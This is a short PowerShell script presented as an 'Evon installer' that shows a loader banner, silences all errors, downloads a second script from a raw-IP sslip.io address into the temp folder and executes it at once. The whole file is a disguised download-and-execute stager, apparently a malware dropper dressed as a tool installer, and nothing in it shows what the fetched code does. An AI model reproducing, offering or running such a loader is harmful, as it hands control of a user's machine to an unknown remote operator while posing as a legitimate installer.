# Evon installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Evon loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Evon.ps1' -OutFile $p
& $p
